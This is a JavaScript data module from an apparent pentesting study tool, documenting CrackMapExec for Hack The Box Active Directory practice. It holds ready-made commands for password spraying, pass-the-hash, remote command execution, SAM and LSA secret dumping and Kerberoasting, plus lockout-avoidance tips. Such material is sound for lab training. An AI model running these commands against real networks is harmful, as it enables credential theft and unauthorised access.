// NullPath Tool — CrackMapExec (Tier 1 Depth Upgrade)
import { ToolCategory, ToolTier, Difficulty, HTBFrequency, AttackPhase } from '../schema.js';
export default {
  id: 'crackmapexec', name: 'CrackMapExec', category: ToolCategory.SMB_WINDOWS, tier: ToolTier.TIER_1,
  platforms: ['Linux'], website: 'https://github.com/byt3bl33d3r/CrackMapExec', github: 'https://github.com/byt3bl33d3r/CrackMapExec',
  attackPhases: [AttackPhase.RECON, AttackPhase.FOOTHOLD, AttackPhase.POST_EXPLOIT],
  whatItIs: {
    oneLiner: 'Swiss army knife for pentesting Active Directory / Windows networks.',
    longDescription: 'CrackMapExec (CME) is a post-exploitation tool that helps automate assessing the security of large Active Directory networks. It supports SMB, WinRM, LDAP, MSSQL, RDP, and SSH protocols. Think of it as the one tool that ties together everything in an AD engagement — enumeration, credential testing, lateral movement, and command execution.',
    keyCapabilities: [
      'Password spraying across entire networks', 'Pass-the-hash authentication', 'Share enumeration',
      'User/group enumeration via LDAP', 'Command execution (WMI, SMBExec, PSExec)', 'Mimikatz integration',
      'Kerberoasting', 'BloodHound data collection', 'Credential database for tracking found creds',
    ],
  },
  installation: { methods: [{ platform: 'Kali', command: 'sudo apt install crackmapexec', notes: 'Pre-installed' }, { platform: 'pipx', command: 'pipx install crackmapexec', notes: 'Isolated install' }], verifyCommand: 'crackmapexec --version', requiredPrivileges: 'None' },
  coreConcepts: [
    { name: 'Protocols', items: [
      { flag: 'smb', name: 'SMB (445)', description: 'Share enum, user enum, pass spray, exec', difficulty: Difficulty.BEGINNER },
      { flag: 'winrm', name: 'WinRM (5985)', description: 'Remote PowerShell execution', difficulty: Difficulty.BEGINNER },
      { flag: 'ldap', name: 'LDAP (389)', description: 'AD enumeration, user/group queries', difficulty: Difficulty.INTERMEDIATE },
      { flag: 'mssql', name: 'MSSQL (1433)', description: 'SQL Server auth testing, xp_cmdshell', difficulty: Difficulty.INTERMEDIATE },
    ]},
    { name: 'Authentication', items: [
      { flag: '-u / -p', name: 'Credentials', description: 'Username and password', difficulty: Difficulty.BEGINNER },
      { flag: '-H', name: 'Hash', description: 'NTLM hash for pass-the-hash', difficulty: Difficulty.INTERMEDIATE },
      { flag: '-d', name: 'Domain', description: 'AD domain name', difficulty: Difficulty.BEGINNER },
      { flag: '--local-auth', name: 'Local Auth', description: 'Authenticate as local user, not domain', difficulty: Difficulty.INTERMEDIATE },
    ]},
    { name: 'Actions', items: [
      { flag: '--shares', name: 'List Shares', description: 'Enumerate SMB shares', difficulty: Difficulty.BEGINNER },
      { flag: '--users', name: 'List Users', description: 'Enumerate domain users', difficulty: Difficulty.BEGINNER },
      { flag: '-x', name: 'Execute CMD', description: 'Execute command via WMI', difficulty: Difficulty.INTERMEDIATE },
      { flag: '-X', name: 'Execute PS', description: 'Execute PowerShell command', difficulty: Difficulty.INTERMEDIATE },
      { flag: '--sam', name: 'Dump SAM', description: 'Dump local SAM database (needs admin)', difficulty: Difficulty.INTERMEDIATE },
      { flag: '--lsa', name: 'Dump LSA', description: 'Dump LSA secrets', difficulty: Difficulty.ADVANCED },
      { flag: '-M', name: 'Module', description: 'Run a CME module', difficulty: Difficulty.ADVANCED },
    ]},
  ],
  beginnerUsage: [
    { title: 'Enumerate SMB Shares', command: 'crackmapexec smb 10.10.10.x -u guest -p "" --shares', explanation: 'List all accessible SMB shares. Guest/null session often works.', output: 'SMB  10.10.10.x  445  DC01  [+] active.htb\\guest: \nSMB  10.10.10.x  445  DC01  Share   Permissions  Remark\nSMB  10.10.10.x  445  DC01  IPC$    READ         Remote IPC\nSMB  10.10.10.x  445  DC01  NETLOGON READ        Logon scripts\nSMB  10.10.10.x  445  DC01  Replication READ     ' },
    { title: 'Password Spray', command: 'crackmapexec smb 10.10.10.x -u users.txt -p "Summer2024!" -d domain.htb --continue-on-success', explanation: 'Test one password against many users. --continue-on-success finds ALL matches, not just the first.', tips: ['Green [+] = valid creds', '(Pwn3d!) means you have admin access on that host'] },
    { title: 'Enumerate Users', command: 'crackmapexec smb 10.10.10.x -u validuser -p "password" --users', explanation: 'List all domain users once you have valid creds.' },
  ],
  intermediateUsage: [
    { title: 'Pass-the-Hash', command: 'crackmapexec smb 10.10.10.x -u administrator -H aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0', explanation: 'Authenticate with NTLM hash. Don\'t need to crack the password.' },
    { title: 'Spray Across Subnet', command: 'crackmapexec smb 10.10.10.0/24 -u user -p pass -d domain.htb', explanation: 'Test credentials against every host in the subnet. Find where a user has admin rights.' },
    { title: 'Command Execution', command: 'crackmapexec smb 10.10.10.x -u admin -p "pass" -x "whoami /all"', explanation: 'Execute a command on the target via WMI. Requires admin access.' },
    { title: 'Dump SAM', command: 'crackmapexec smb 10.10.10.x -u admin -p "pass" --sam', explanation: 'Dump local SAM hashes. Gets all local user NTLM hashes.' },
  ],
  advancedUsage: [
    { title: 'Kerberoasting via CME', command: 'crackmapexec ldap 10.10.10.x -u user -p pass --kerberoasting kerb.txt', explanation: 'Request TGS tickets for service accounts. Crack offline with hashcat.' },
    { title: 'BloodHound Collection', command: 'crackmapexec ldap 10.10.10.x -u user -p pass -M bloodhound -o COLLECTION=all', explanation: 'Collect BloodHound data without running SharpHound on the target.' },
  ],
  htbRecipes: [
    { name: 'AD Enumeration Chain', frequency: HTBFrequency.COMMON, difficulty: Difficulty.INTERMEDIATE, commands: [
      { step: 1, command: 'crackmapexec smb 10.10.10.x -u "" -p "" --shares', description: 'Null session share enum' },
      { step: 2, command: 'crackmapexec smb 10.10.10.x -u user -p pass --users', description: 'List domain users' },
      { step: 3, command: 'crackmapexec smb 10.10.10.0/24 -u user -p pass --shares', description: 'Map all shares in the network' },
      { step: 4, command: 'crackmapexec smb 10.10.10.x -u admin -p pass --sam', description: 'Dump SAM on admin hosts' },
    ], seenIn: ['Most HTB AD machines'] },
  ],
  commonMistakes: [
    { mistake: 'Not using --continue-on-success for password sprays', why: 'Stops at first match. You miss other valid accounts.', fix: 'Always add --continue-on-success for spraying.' },
    { mistake: 'Spraying too aggressively', why: 'Account lockout policies (usually 5 attempts).', fix: 'Use ONE password across all users per spray round. Wait between rounds.' },
    { mistake: 'Forgetting to check WinRM', why: 'Many users have WinRM access but not SMB admin.', fix: 'Test with: crackmapexec winrm instead of smb.' },
  ],
  seeAlso: { tools: ['impacket-psexec', 'bloodhound', 'kerbrute', 'enum4linux-ng', 'smbclient'], technologies: [], externalLinks: [] },
};
